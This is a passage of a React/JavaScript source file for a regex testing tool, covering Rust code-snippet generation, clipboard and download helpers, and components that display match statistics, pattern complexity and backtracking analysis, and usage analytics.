    code += `pub fn find_matches(text: &str) -> Vec<&str> {\n`;
    code += `    ${codeOptions.variableName.toUpperCase()}.find_iter(text).map(|m| m.as_str()).collect()\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.replace) {
    code += `pub fn replace_matches(text: &str, replacement: &str) -> String {\n`;
    code += `    ${codeOptions.variableName.toUpperCase()}.replace_all(text, replacement).to_string()\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.split) {
    code += `pub fn split_by_pattern(text: &str) -> Vec<&str> {\n`;
    code += `    ${codeOptions.variableName.toUpperCase()}.split(text).collect()\n`;
    code += `}\n\n`;
  }

  // Additional utility function for detailed matches
  if (generatedFunctions.find) {
    code += `pub fn find_matches_detailed(text: &str) -> Vec<regex::Match> {\n`;
    code += `    ${codeOptions.variableName.toUpperCase()}.find_iter(text).collect()\n`;
    code += `}\n\n`;
  }

  // Example usage
  if (codeOptions.includeExample && testText) {
    code += `fn main() {\n`;
    code += `    let test_string = "${testText.replace(/"/g, '\\"')}";\n\n`;
    
    if (generatedFunctions.validate) {
      code += `    println!("Validation result: {}", ${codeOptions.functionName}(test_string));\n`;
    }
    
    if (generatedFunctions.find) {
      code += `    println!("Matches: {:?}", find_matches(test_string));\n`;
      code += `    println!("Detailed matches count: {}", find_matches_detailed(test_string).count());\n`;
    }
    
    if (generatedFunctions.replace) {
      code += `    println!("Replaced: {}", replace_matches(test_string, "REPLACEMENT"));\n`;
    }
    
    if (generatedFunctions.split) {
      code += `    println!("Split result: {:?}", split_by_pattern(test_string));\n`;
    }
    
    code += `}\n`;
  }

  return code;
};

  // Copy code to clipboard
  const copyToClipboard = async () => {
    try {
      await navigator.clipboard.writeText(codeSnippets[selectedLanguage]);
      setError('✅ Code copied to clipboard!');
      setTimeout(() => setError(''), 3000);
    } catch (err) {
      setError('❌ Failed to copy code to clipboard');
    }
  };

  // Download code as file
  const downloadCode = () => {
    const languageExtensions = {
      javascript: 'js',
      python: 'py',
      java: 'java',
      csharp: 'cs',
      php: 'php',
      go: 'go',
      rust: 'rs'
    };

    const extension = languageExtensions[selectedLanguage];
    const blob = new Blob([codeSnippets[selectedLanguage]], { type: 'text/plain' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `${codeOptions.functionName}.${extension}`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  // Update code generation when pattern or options change
  useEffect(() => {
    generateCodeSnippets();
  }, [generateCodeSnippets]);

  // Real-time monitoring controls
const toggleRealTimeMonitoring = () => {
  setRealTimeStats(prev => ({
    ...prev,
    isMonitoring: !prev.isMonitoring,
    matchHistory: !prev.isMonitoring ? [] : prev.matchHistory,
    peakMatches: !prev.isMonitoring ? 0 : prev.peakMatches
  }));
};

const clearStatistics = () => {
  setMatchStats({
    totalMatches: 0,
    uniqueMatches: 0,
    averageMatchLength: 0,
    matchLengthDistribution: {},
    executionTime: 0,
    matchPositions: [],
    groupStats: {},
    performance: {
      matchesPerSecond: 0,
      memoryUsage: 0,
      complexity: 'Low'
    }
  });
  setRealTimeStats(prev => ({
    ...prev,
    matchHistory: [],
    peakMatches: 0,
    currentRate: 0
  }));
};

// Export statistics data
const exportStatistics = () => {
  const data = {
    pattern,
    testTextLength: testText.length,
    flags: getFlagString(),
    statistics: matchStats,
    timestamp: new Date().toISOString()
  };
  
  const blob = new Blob([JSON.stringify(data, null, 2)], { 
    type: 'application/json' 
  });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = `regex-statistics-${new Date().toISOString().split('T')[0]}.json`;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
};

// Statistics Display Component
const StatisticsDisplay = ({ stats, realTimeStats, onToggleMonitoring, onClearStats, onExport }) => {
  const [activeTab, setActiveTab] = useState('overview');

  const formatNumber = (num) => {
    if (typeof num !== 'number') return '0';
    return num.toFixed(2).replace(/\.00$/, '');
  };

  const formatBytes = (bytes) => {
    if (bytes < 1024) return bytes + ' B';
    if (bytes < 1048576) return (bytes / 1024).toFixed(2) + ' KB';
    return (bytes / 1048576).toFixed(2) + ' MB';
  };

  const getComplexityColor = (complexity) => {
    switch (complexity) {
      case 'Low': return '#00aa00';
      case 'Medium': return '#ffaa00';
      case 'High': return '#ff4444';
      case 'Very High': return '#aa0000';
      default: return '#666666';
    }
  };

  return (
    <div className="statistics-section">
      <div className="statistics-header">
        <h3>📊 Match Statistics & Analytics</h3>
        <div className="statistics-controls">
          <button 
            onClick={onToggleMonitoring}
            className={`control-btn ${realTimeStats.isMonitoring ? 'active' : ''}`}
          >
            {realTimeStats.isMonitoring ? '🔴 Stop Monitoring' : '🟢 Start Monitoring'}
          </button>
          <button onClick={onClearStats} className="control-btn secondary">
            🗑️ Clear Stats
          </button>
          <button onClick={onExport} className="control-btn secondary">
            📤 Export Data
          </button>
        </div>
      </div>

      {/* Quick Stats Overview */}
      <div className="quick-stats">
        <div className="stat-card">
          <div className="stat-value">{stats.totalMatches}</div>
          <div className="stat-label">Total Matches</div>
        </div>
        <div className="stat-card">
          <div className="stat-value">{stats.uniqueMatches}</div>
          <div className="stat-label">Unique Matches</div>
        </div>
        <div className="stat-card">
          <div className="stat-value">{formatNumber(stats.averageMatchLength)}</div>
          <div className="stat-label">Avg. Length</div>
        </div>
        <div className="stat-card">
          <div className="stat-value">{formatNumber(stats.executionTime)}ms</div>
          <div className="stat-label">Execution Time</div>
        </div>
        <div className="stat-card">
          <div className="stat-value" style={{ color: getComplexityColor(stats.performance.complexity) }}>
            {stats.performance.complexity}
          </div>
          <div className="stat-label">Pattern Complexity</div>
        </div>
      </div>

      {/* Statistics Tabs */}
      <div className="statistics-tabs">
        <button 
          className={`statistics-tab ${activeTab === 'overview' ? 'active' : ''}`}
          onClick={() => setActiveTab('overview')}
        >
          📈 Overview
        </button>
        <button 
          className={`statistics-tab ${activeTab === 'performance' ? 'active' : ''}`}
          onClick={() => setActiveTab('performance')}
        >
          ⚡ Performance
        </button>
        <button 
          className={`statistics-tab ${activeTab === 'distribution' ? 'active' : ''}`}
          onClick={() => setActiveTab('distribution')}
        >
          📊 Distribution
        </button>
        <button 
          className={`statistics-tab ${activeTab === 'realtime' ? 'active' : ''}`}
          onClick={() => setActiveTab('realtime')}
        >
          🔄 Real-time
        </button>
      </div>

      {/* Tab Content */}
      <div className="statistics-content">
        {activeTab === 'overview' && (
          <div className="tab-panel">
            <div className="stats-grid">
              <div className="stats-group">
                <h4>Match Information</h4>
                <div className="stats-list">
                  <div className="stat-item">
                    <span className="stat-name">Total Matches:</span>
                    <span className="stat-value">{stats.totalMatches}</span>
                  </div>
                  <div className="stat-item">
                    <span className="stat-name">Unique Matches:</span>
                    <span className="stat-value">{stats.uniqueMatches}</span>
                  </div>
                  <div className="stat-item">
                    <span className="stat-name">Match Density:</span>
                    <span className="stat-value">
                      {testText ? formatNumber((stats.totalMatches / testText.length) * 100) : '0'}%
                    </span>
                  </div>
                  <div className="stat-item">
                    <span className="stat-name">Average Match Length:</span>
                    <span className="stat-value">{formatNumber(stats.averageMatchLength)} chars</span>
                  </div>
                </div>
              </div>

              <div className="stats-group">
                <h4>Performance Metrics</h4>
                <div className="stats-list">
                  <div className="stat-item">
                    <span className="stat-name">Execution Time:</span>
                    <span className="stat-value">{formatNumber(stats.executionTime)} ms</span>
                  </div>
                  <div className="stat-item">
                    <span className="stat-name">Matches per Second:</span>
                    <span className="stat-value">{formatNumber(stats.performance.matchesPerSecond)}</span>
                  </div>
                  <div className="stat-item">
                    <span className="stat-name">Memory Usage:</span>
                    <span className="stat-value">{formatBytes(stats.performance.memoryUsage)}</span>
                  </div>
                  <div className="stat-item">
                    <span className="stat-name">Pattern Complexity:</span>
                    <span 
                      className="stat-value"
                      style={{ color: getComplexityColor(stats.performance.complexity) }}
                    >
                      {stats.performance.complexity}
                    </span>
                  </div>
                </div>
              </div>
            </div>

            {/* Group Statistics */}
            {Object.keys(stats.groupStats).length > 0 && (
              <div className="group-stats">
                <h4>Capture Group Statistics</h4>
                <div className="groups-grid">
                  {Object.entries(stats.groupStats).map(([groupName, groupData]) => (
                    <div key={groupName} className="group-card">
                      <div className="group-header">{groupName}</div>
                      <div className="group-stats-list">
                        <div className="group-stat">
                          <span>Count:</span>
                          <span>{groupData.count}</span>
                        </div>
                        <div className="group-stat">
                          <span>Unique:</span>
                          <span>{groupData.uniqueCount}</span>
                        </div>
                        <div className="group-stat">
                          <span>Avg. Length:</span>
                          <span>{formatNumber(groupData.averageLength)}</span>
                        </div>
                      </div>
                    </div>
                  ))}
                </div>
              </div>
            )}
          </div>
        )}

        {activeTab === 'performance' && (
          <div className="tab-panel">
            <div className="performance-metrics">
              <div className="metric-card">
                <h5>Efficiency Score</h5>
                <div className="metric-value">
                  {stats.totalMatches > 0 ? 
                    formatNumber((stats.performance.matchesPerSecond / Math.max(1, stats.performance.memoryUsage)) * 1000) 
                    : '0'}
                </div>
                <div className="metric-description">Higher is better</div>
              </div>
              
              <div className="metric-card">
                <h5>Memory Efficiency</h5>
                <div className="metric-value">
                  {stats.performance.memoryUsage > 0 ? 
                    formatNumber(stats.totalMatches / stats.performance.memoryUsage) 
                    : '0'}
                </div>
                <div className="metric-description">Matches per byte</div>
              </div>

              <div className="metric-card">
                <h5>Pattern Complexity</h5>
                <div 
                  className="complexity-indicator"
                  style={{ backgroundColor: getComplexityColor(stats.performance.complexity) }}
                >
                  {stats.performance.complexity}
                </div>
                <div className="metric-description">Algorithm complexity</div>
              </div>
            </div>

            <div className="performance-tips">
              <h5>Performance Tips</h5>
              {stats.performance.complexity === 'Very High' && (
                <div className="tip warning">
                  ⚠️ Consider simplifying your pattern. Very high complexity patterns can cause performance issues.
                </div>
              )}
              {stats.executionTime > 100 && (
                <div className="tip warning">
                  ⚠️ Execution time is high. Consider optimizing your pattern or reducing input size.
                </div>
              )}
              {stats.performance.memoryUsage > 100000 && (
                <div className="tip warning">
                  ⚠️ High memory usage detected. Consider processing in chunks for large inputs.
                </div>
              )}
              {stats.totalMatches === 0 && (
                <div className="tip info">
                  💡 No matches found. Check your pattern and test text.
                </div>
              )}
            </div>
          </div>
        )}

        {activeTab === 'distribution' && (
          <div className="tab-panel">
            <div className="distribution-charts">
              <div className="chart-section">
                <h5>Match Length Distribution</h5>
                <div className="length-bars">
                  {Object.entries(stats.matchLengthDistribution)
                    .sort(([a], [b]) => parseInt(a) - parseInt(b))
                    .slice(0, 10)
                    .map(([length, count]) => (
                      <div key={length} className="length-bar">
                        <div className="bar-label">{length} chars</div>
                        <div className="bar-container">
                          <div 
                            className="bar-fill"
                            style={{ 
                              width: `${(count / stats.totalMatches) * 100}%` 
                            }}
                          ></div>
                        </div>
                        <div className="bar-count">{count}</div>
                      </div>
                    ))
                  }
                </div>
              </div>

              <div className="chart-section">
                <h5>Match Position Heatmap</h5>
                <div className="heatmap">
                  {testText && Array.from({ length: Math.min(50, testText.length) }).map((_, index) => {
                    const position = Math.floor((index / 50) * testText.length);
                    const hasMatch = stats.matchPositions.some(mp => 
                      position >= mp.start && position < mp.end
                    );
                    return (
                      <div
                        key={index}
                        className={`heatmap-cell ${hasMatch ? 'has-match' : ''}`}
                        title={`Position ${position}: ${hasMatch ? 'Match' : 'No match'}`}
                      />
                    );
                  })}
                </div>
                <div className="heatmap-legend">
                  <span className="legend-item">
                    <div className="legend-color has-match"></div>
                    Match Found
                  </span>
                  <span className="legend-item">
                    <div className="legend-color"></div>
                    No Match
                  </span>
                </div>
              </div>
            </div>
          </div>
        )}

        {activeTab === 'realtime' && (
          <div className="tab-panel">
            <div className="realtime-stats">
              <div className="realtime-overview">
                <div className="realtime-card">
                  <div className="realtime-value">{realTimeStats.currentRate.toFixed(1)}</div>
                  <div className="realtime-label">Matches/Sec</div>
                </div>
                <div className="realtime-card">
                  <div className="realtime-value">{realTimeStats.peakMatches}</div>
                  <div className="realtime-label">Peak Matches</div>
                </div>
                <div className="realtime-card">
                  <div className="realtime-value">{realTimeStats.matchHistory.length}</div>
                  <div className="realtime-label">Data Points</div>
                </div>
              </div>

              {realTimeStats.matchHistory.length > 1 && (
                <div className="history-chart">
                  <h5>Match Count History</h5>
                  <div className="chart-container">
                    {realTimeStats.matchHistory.slice(-20).map((entry, index) => {
                      const maxMatches = Math.max(...realTimeStats.matchHistory.map(e => e.matchCount), 1);
                      const height = (entry.matchCount / maxMatches) * 100;
                      return (
                        <div
                          key={index}
                          className="history-bar"
                          style={{ height: `${height}%` }}
                          title={`Time: ${new Date(entry.timestamp).toLocaleTimeString()}, Matches: ${entry.matchCount}`}
                        />
                      );
                    })}
                  </div>
                </div>
              )}

              {realTimeStats.matchHistory.length === 0 && (
                <div className="no-data">
                  <p>No real-time data available. Start monitoring to collect statistics.</p>
                </div>
              )}
            </div>
          </div>
        )}
      </div>
    </div>
  );
};

// Pattern Complexity Display Component
const PatternComplexityDisplay = ({ analysis, getComplexityColor, getRiskColor }) => {
  const [expandedSection, setExpandedSection] = useState('overview');

  const renderScoreBar = (score, color) => (
    <div className="score-bar-container">
      <div 
        className="score-bar-fill"
        style={{ 
          width: `${score}%`,
          backgroundColor: color
        }}
      ></div>
      <div className="score-bar-text">{score}%</div>
    </div>
  );

  const renderMetricCard = (title, value, description, color = null) => (
    <div className="metric-card">
      <div className="metric-title">{title}</div>
      <div 
        className="metric-value"
        style={color ? { color } : {}}
      >
        {value}
      </div>
      <div className="metric-description">{description}</div>
    </div>
  );

  return (
    <div className="complexity-section">
      <div className="complexity-header">
        <h3>🔍 Pattern Complexity Analyzer</h3>
        <span className="complexity-subtitle">
          Detailed analysis of regex pattern complexity and performance
        </span>
      </div>

      {/* Quick Overview */}
      <div className="complexity-overview">
        {renderMetricCard(
          'Overall Complexity',
          analysis.complexityLevel,
          'Pattern complexity score',
          getComplexityColor(analysis.complexityLevel)
        )}
        {renderMetricCard(
          'Performance Risk',
          analysis.performanceRisk,
          'Potential performance impact',
          getRiskColor(analysis.performanceRisk)
        )}
        {renderMetricCard(
          'Readability',
          `${analysis.readabilityScore}/100`,
          'Code maintainability score'
        )}
        {renderMetricCard(
          'Worst Case',
          analysis.performanceMetrics.worstCaseComplexity,
          'Theoretical time complexity'
        )}
      </div>

      {/* Detailed Analysis Tabs */}
      <div className="analysis-tabs">
        <button 
          className={`analysis-tab ${expandedSection === 'overview' ? 'active' : ''}`}
          onClick={() => setExpandedSection('overview')}
        >
          📊 Overview
        </button>
        <button 
          className={`analysis-tab ${expandedSection === 'breakdown' ? 'active' : ''}`}
          onClick={() => setExpandedSection('breakdown')}
        >
          🔧 Pattern Breakdown
        </button>
        <button 
          className={`analysis-tab ${expandedSection === 'performance' ? 'active' : ''}`}
          onClick={() => setExpandedSection('performance')}
        >
          ⚡ Performance
        </button>
        <button 
          className={`analysis-tab ${expandedSection === 'suggestions' ? 'active' : ''}`}
          onClick={() => setExpandedSection('suggestions')}
        >
          💡 Optimization
        </button>
      </div>

      {/* Tab Content */}
      <div className="analysis-content">
        {expandedSection === 'overview' && (
          <div className="tab-panel">
            <div className="score-breakdown">
              <h4>Complexity Score Breakdown</h4>
              {renderScoreBar(analysis.overallScore, getComplexityColor(analysis.complexityLevel))}
              
              <div className="score-interpretation">
                <div className="interpretation-card">
                  <h5>What this score means:</h5>
                  <p>
                    {analysis.overallScore < 25 ? 'Your pattern is simple and efficient. Great for most use cases.' :
                     analysis.overallScore < 50 ? 'Moderate complexity. Should perform well in typical scenarios.' :
                     analysis.overallScore < 75 ? 'High complexity. Monitor performance with large inputs.' :
                     'Very high complexity. Consider optimization for production use.'}
                  </p>
                </div>
              </div>

              <div className="quick-stats-grid">
                <div className="quick-stat">
                  <span className="stat-label">Pattern Length:</span>
                  <span className="stat-value">{pattern.length} chars</span>
                </div>
                <div className="quick-stat">
                  <span className="stat-label">Total Features:</span>
                  <span className="stat-value">
                    {Object.values(analysis.patternBreakdown).reduce((a, b) => a + b, 0)}
                  </span>
                </div>
                <div className="quick-stat">
                  <span className="stat-label">Max Nesting:</span>
                  <span className="stat-value">{analysis.patternStructure.nestingDepth}</span>
                </div>
                <div className="quick-stat">
                  <span className="stat-label">Backtracking Risk:</span>
                  <span 
                    className="stat-value"
                    style={{ color: getRiskColor(analysis.performanceMetrics.backtrackingRisk) }}
                  >
                    {analysis.performanceMetrics.backtrackingRisk}
                  </span>
                </div>
              </div>
            </div>
          </div>
        )}

        {expandedSection === 'breakdown' && (
          <div className="tab-panel">
            <div className="breakdown-grid">
              <div className="breakdown-group">
                <h5>Pattern Features</h5>
                <div className="features-list">
                  {Object.entries(analysis.patternBreakdown).map(([feature, count]) => (
                    <div key={feature} className="feature-item">
                      <span className="feature-name">
                        {feature.charAt(0).toUpperCase() + feature.slice(1).replace(/([A-Z])/g, ' $1')}:
                      </span>
                      <span className="feature-count">{count}</span>
                    </div>
                  ))}
                </div>
              </div>

              <div className="breakdown-group">
                <h5>Structural Analysis</h5>
                <div className="structure-list">
                  <div className="structure-item">
                    <span className="structure-name">Nesting Depth:</span>
                    <span className="structure-value">{analysis.patternStructure.nestingDepth}</span>
                  </div>
                  <div className="structure-item">
                    <span className="structure-name">Longest Alternation:</span>
                    <span className="structure-value">{analysis.patternStructure.longestAlternation} branches</span>
                  </div>
                  <div className="structure-item">
                    <span className="structure-name">Quantifier Chains:</span>
                    <span className="structure-value">{analysis.patternStructure.quantifierChains}</span>
                  </div>
                </div>
              </div>
            </div>

            <div className="breakdown-chart">
              <h5>Feature Distribution</h5>
              <div className="chart-bars">
                {Object.entries(analysis.patternBreakdown)
                  .filter(([_, count]) => count > 0)
                  .sort(([_, a], [__, b]) => b - a)
                  .map(([feature, count]) => {
                    const totalFeatures = Object.values(analysis.patternBreakdown).reduce((a, b) => a + b, 0);
                    const percentage = totalFeatures > 0 ? (count / totalFeatures) * 100 : 0;
                    return (
                      <div key={feature} className="chart-bar">
                        <div className="bar-label">
                          {feature.charAt(0).toUpperCase() + feature.slice(1).replace(/([A-Z])/g, ' $1')}
                        </div>
                        <div className="bar-container">
                          <div 
                            className="bar-fill"
                            style={{ width: `${percentage}%` }}
                          ></div>
                        </div>
                        <div className="bar-count">{count}</div>
                      </div>
                    );
                  })}
              </div>
            </div>
          </div>
        )}

        {expandedSection === 'performance' && (
          <div className="tab-panel">
            <div className="performance-metrics-grid">
              <div className="performance-card critical">
                <div className="performance-icon">⏱️</div>
                <div className="performance-content">
                  <h5>Time Complexity</h5>
                  <div className="performance-value">{analysis.performanceMetrics.worstCaseComplexity}</div>
                  <div className="performance-description">
                    {analysis.performanceMetrics.worstCaseComplexity === 'O(2^n)' 
                      ? 'Exponential time - avoid with large inputs'
                      : analysis.performanceMetrics.worstCaseComplexity === 'O(n^2)'
                      ? 'Quadratic time - monitor with large inputs'
                      : 'Linear time - efficient for all inputs'}
                  </div>
                </div>
              </div>

              <div className="performance-card warning">
                <div className="performance-icon">🔄</div>
                <div className="performance-content">
                  <h5>Backtracking Risk</h5>
                  <div 
                    className="performance-value"
                    style={{ color: getRiskColor(analysis.performanceMetrics.backtrackingRisk) }}
                  >
                    {analysis.performanceMetrics.backtrackingRisk}
                  </div>
                  <div className="performance-description">
                    {analysis.performanceMetrics.backtrackingRisk === 'Very High'
                      ? 'High risk of catastrophic backtracking'
                      : analysis.performanceMetrics.backtrackingRisk === 'High'
                      ? 'Significant backtracking possible'
                      : analysis.performanceMetrics.backtrackingRisk === 'Medium'
                      ? 'Moderate backtracking risk'
                      : 'Low backtracking risk'}
                  </div>
                </div>
              </div>

              <div className="performance-card info">
                <div className="performance-icon">💾</div>
                <div className="performance-content">
                  <h5>Memory Usage</h5>
                  <div className="performance-value">{analysis.performanceMetrics.memoryUsage}</div>
                  <div className="performance-description">
                    {analysis.performanceMetrics.memoryUsage === 'Very High'
                      ? 'High memory consumption expected'
                      : analysis.performanceMetrics.memoryUsage === 'High'
                      ? 'Moderate memory usage'
                      : analysis.performanceMetrics.memoryUsage === 'Medium'
                      ? 'Reasonable memory usage'
                      : 'Low memory footprint'}
                  </div>
                </div>
              </div>
            </div>

            <div className="performance-tips">
              <h5>Performance Considerations</h5>
              <div className="tips-list">
                {analysis.performanceMetrics.worstCaseComplexity === 'O(2^n)' && (
                  <div className="tip critical">
                    <strong>Critical:</strong> Exponential complexity detected. This pattern may become extremely slow with larger inputs.
                  </div>
                )}
                {analysis.performanceMetrics.backtrackingRisk === 'Very High' && (
                  <div className="tip critical">
                    <strong>Critical:</strong> High backtracking risk. Consider using atomic groups or possessive quantifiers.
                  </div>
                )}
                {analysis.patternStructure.quantifierChains > 0 && (
                  <div className="tip warning">
                    <strong>Warning:</strong> Nested quantifiers can cause exponential backtracking.
                  </div>
                )}
                {analysis.patternBreakdown.alternations > 5 && (
                  <div className="tip warning">
                    <strong>Warning:</strong> Many alternations can significantly slow down matching.
                  </div>
                )}
                {analysis.performanceRisk === 'Low' && (
                  <div className="tip success">
                    <strong>Good:</strong> Pattern has low performance risk and should perform well.
                  </div>
                )}
              </div>
            </div>
          </div>
        )}

        {expandedSection === 'suggestions' && (
          <div className="tab-panel">
            <div className="suggestions-list">
              {analysis.optimizationSuggestions.length === 0 ? (
                <div className="no-suggestions">
                  <div className="success-icon">✅</div>
                  <h5>No Optimization Needed</h5>
                  <p>Your pattern is well-optimized and follows good practices.</p>
                </div>
              ) : (
                analysis.optimizationSuggestions.map((suggestion, index) => (
                  <div key={index} className={`suggestion-item ${suggestion.type}`}>
                    <div className="suggestion-header">
                      <span className="suggestion-type">{suggestion.type.toUpperCase()}</span>
                      <span className="suggestion-icon">
                        {suggestion.type === 'critical' ? '🚨' :
                         suggestion.type === 'warning' ? '⚠️' :
                         suggestion.type === 'info' ? 'ℹ️' : '✅'}
                      </span>
                    </div>
                    <div className="suggestion-message">{suggestion.message}</div>
                    <div className="suggestion-action">
                      <strong>Suggestion:</strong> {suggestion.suggestion}
                    </div>
                  </div>
                ))
              )}
            </div>

            <div className="best-practices">
              <h5>Regex Best Practices</h5>
              <div className="practices-grid">
                <div className="practice-card">
                  <div className="practice-icon">🎯</div>
                  <div className="practice-content">
                    <h6>Be Specific</h6>
                    <p>Use specific character classes instead of .* when possible</p>
                  </div>
                </div>
                <div className="practice-card">
                  <div className="practice-icon">⚡</div>
                  <div className="practice-content">
                    <h6>Avoid Backtracking</h6>
                    <p>Use possessive quantifiers (*+, ++) to prevent backtracking</p>
                  </div>
                </div>
                <div className="practice-card">
                  <div className="practice-icon">📚</div>
                  <div className="practice-content">
                    <h6>Use Anchors</h6>
                    <p>Anchor patterns with ^ and $ to improve performance</p>
                  </div>
                </div>
                <div className="practice-card">
                  <div className="practice-icon">🔧</div>
                  <div className="practice-content">
                    <h6>Optimize Groups</h6>
                    <p>Use non-capturing groups (?: ) when capture isn't needed</p>
                  </div>
                </div>
              </div>
            </div>
          </div>
        )}
      </div>
    </div>
  );
};

const PatternUsageAnalytics = ({ 
  analytics, 
  timeRange, 
  onTimeRangeChange, 
  onClearAnalytics, 
  onExportAnalytics 
}) => {
  const [activeView, setActiveView] = useState('overview');
  
  const performanceTrends = getPerformanceTrends(analytics.performanceHistory, timeRange);
  const filteredHistory = analytics.patternHistory.slice(0, 50); // Recent 50 patterns

  const formatPercentage = (value) => {
    return `${value.toFixed(1)}%`;
  };

  const formatTime = (ms) => {
    return ms < 1000 ? `${ms.toFixed(1)}ms` : `${(ms / 1000).toFixed(2)}s`;
  };

  const getCategoryColor = (category) => {
    const colors = {
      email: '#ff6b6b',
      url: '#4ecdc4',
      phone: '#45b7d1',
      date: '#96ceb4',
      number: '#feca57',
      text: '#ff9ff3',
      validation: '#54a0ff',
      extraction: '#5f27cd',
      replacement: '#00d2d3',
      other: '#8395a7'
    };
    return colors[category] || '#8395a7';
  };

  return (
    <div className="analytics-section">
      <div className="analytics-header">
        <h3>📈 Pattern Usage Analytics</h3>
        <div className="analytics-controls">
          <select 
            value={timeRange} 
            onChange={(e) => onTimeRangeChange(e.target.value)}
            className="time-range-select"
          >
            <option value="7d">Last 7 Days</option>
            <option value="30d">Last 30 Days</option>
            <option value="90d">Last 90 Days</option>
            <option value="all">All Time</option>
          </select>
          <button onClick={onExportAnalytics} className="control-btn secondary">
            📤 Export Data
          </button>
          <button onClick={onClearAnalytics} className="control-btn danger">
            🗑️ Clear Data
          </button>
        </div>
      </div>

      {/* Analytics Navigation */}
      <div className="analytics-nav">
        <button 
          className={`analytics-nav-btn ${activeView === 'overview' ? 'active' : ''}`}
          onClick={() => setActiveView('overview')}
        >
          📊 Overview
        </button>
        <button 
          className={`analytics-nav-btn ${activeView === 'patterns' ? 'active' : ''}`}
          onClick={() => setActiveView('patterns')}
        >
           Most Used
        </button>
        <button 
          className={`analytics-nav-btn ${activeView === 'mistakes' ? 'active' : ''}`}
          onClick={() => setActiveView('mistakes')}
        >
          Common Mistakes
        </button>
        <button 
          className={`analytics-nav-btn ${activeView === 'performance' ? 'active' : ''}`}
          onClick={() => setActiveView('performance')}
        >
          ⚡ Performance
        </button>
        <button 
          className={`analytics-nav-btn ${activeView === 'categories' ? 'active' : ''}`}
          onClick={() => setActiveView('categories')}
        >
          Categories
        </button>
      </div>

      {/* Analytics Content */}
      <div className="analytics-content">
        {activeView === 'overview' && (
          <div className="analytics-overview">
            <div className="overview-stats">
              <div className="stat-card large">
                <div className="stat-value">{analytics.usageStats.totalTests || 0}</div>
                <div className="stat-label">Total Tests</div>
              </div>
              <div className="stat-card large">
                <div className="stat-value">{analytics.usageStats.successfulTests || 0}</div>
                <div className="stat-label">Successful</div>
              </div>
              <div className="stat-card large">
                <div className="stat-value">{analytics.usageStats.failedTests || 0}</div>
                <div className="stat-label">Failed</div>
              </div>
              <div className="stat-card large">
                <div className="stat-value">{Math.round(analytics.usageStats.averageComplexity || 0)}</div>
                <div className="stat-label">Avg Complexity</div>
              </div>
            </div>

            <div className="overview-grid">
              <div className="overview-card">
                <h4>Most Used Pattern</h4>
                <div className="pattern-preview">
                  <code>{analytics.usageStats.mostUsedPattern || 'No data'}</code>
                </div>
                {analytics.usageStats.patternCounts && (
                  <div className="pattern-count">
                    Used {analytics.usageStats.patternCounts[analytics.usageStats.mostUsedPattern] || 0} times
                  </div>
                )}
              </div>

              <div className="overview-card">
                <h4>Peak Usage Time</h4>
                <div className="peak-time">
                  <span className="time-value">{analytics.usageStats.peakUsageTime || 'N/A'}</span>
                  <span className="time-label">Most active hour</span>
                </div>
              </div>

              <div className="overview-card">
                <h4>Success Rate</h4>
                <div className="success-rate">
                  <div className="rate-value">
                    {analytics.usageStats.totalTests ? 
                      formatPercentage((analytics.usageStats.successfulTests / analytics.usageStats.totalTests) * 100) 
                      : '0%'}
                  </div>
                  <div className="rate-bar">
                    <div 
                      className="rate-fill"
                      style={{ 
                        width: analytics.usageStats.totalTests ? 
                          `${(analytics.usageStats.successfulTests / analytics.usageStats.totalTests) * 100}%` 
                          : '0%' 
                      }}
                    ></div>
                  </div>
                </div>
              </div>
            </div>
          </div>
        )}

        {activeView === 'patterns' && (
          <div className="patterns-view">
            <h4>Recent Patterns</h4>
            <div className="patterns-list">
              {filteredHistory.length === 0 ? (
                <div className="no-data">No pattern history available</div>
              ) : (
                filteredHistory.map((record, index) => (
                  <div key={record.id} className="pattern-item">
                    <div className="pattern-header">
                      <span className="pattern-index">#{index + 1}</span>
                      <span className={`pattern-status ${record.success ? 'success' : 'error'}`}>
                        {record.success ? '✅' : '❌'}
                      </span>
                      <span className="pattern-time">
                        {new Date(record.timestamp).toLocaleDateString()}
                      </span>
                    </div>
                    <code className="pattern-content">{record.pattern}</code>
                    <div className="pattern-meta">
                      <span className="meta-item">Matches: {record.matchesCount}</span>
                      <span className="meta-item">Time: {formatTime(record.executionTime)}</span>
                      <span className="meta-item">Complexity: {record.complexity}</span>
                    </div>
                    {record.error && (
                      <div className="pattern-error">Error: {record.error}</div>
                    )}
                  </div>
                ))
              )}
            </div>
          </div>
        )}

        {activeView === 'mistakes' && (
          <div className="mistakes-view">
            <h4>Common Mistakes & Errors</h4>
            {analytics.commonMistakes.length === 0 ? (
              <div className="no-data">No common mistakes identified yet</div>
            ) : (
              <div className="mistakes-list">
                {analytics.commonMistakes.map((mistake, index) => (
                  <div key={index} className="mistake-item">
                    <div className="mistake-header">
                      <span className="mistake-frequency">
                        {formatPercentage(mistake.frequency)}
                      </span>
                      <span className="mistake-count">
                        {mistake.count} occurrence{mistake.count !== 1 ? 's' : ''}
                      </span>
                    </div>
                    <div className="mistake-error">{mistake.error}</div>
                    <div className="mistake-suggestion">
                      <strong>💡 Suggestion:</strong> {mistake.suggestion}
                    </div>
                  </div>
                ))}
              </div>
            )}
          </div>
        )}

        {activeView === 'performance' && (
          <div className="performance-view">
            <h4>Performance Trends</h4>
            <div className="performance-metrics">
              <div className="performance-card">
                <h5>Average Execution Time</h5>
                <div className="metric-value">
                  {formatTime(performanceTrends.averageExecutionTime)}
                </div>
                <div className="metric-label">Across all tests</div>
              </div>
              <div className="performance-card">
                <h5>Average Matches</h5>
                <div className="metric-value">
                  {performanceTrends.averageMatches.toFixed(1)}
                </div>
                <div className="metric-label">Per test</div>
              </div>
            </div>

            <div className="complexity-performance">
              <h5>Performance by Complexity Level</h5>
              <div className="complexity-bars">
                {Object.entries(performanceTrends.performanceByComplexity).map(([level, time]) => (
                  <div key={level} className="complexity-bar">
                    <div className="bar-label">{level}</div>
                    <div className="bar-container">
                      <div 
                        className="bar-fill"
                        style={{ width: `${Math.min(100, (time / 1000) * 100)}%` }}
                      ></div>
                    </div>
                    <div className="bar-time">{formatTime(time)}</div>
                  </div>
                ))}
              </div>
            </div>

            {performanceTrends.timeSeries.length > 0 && (
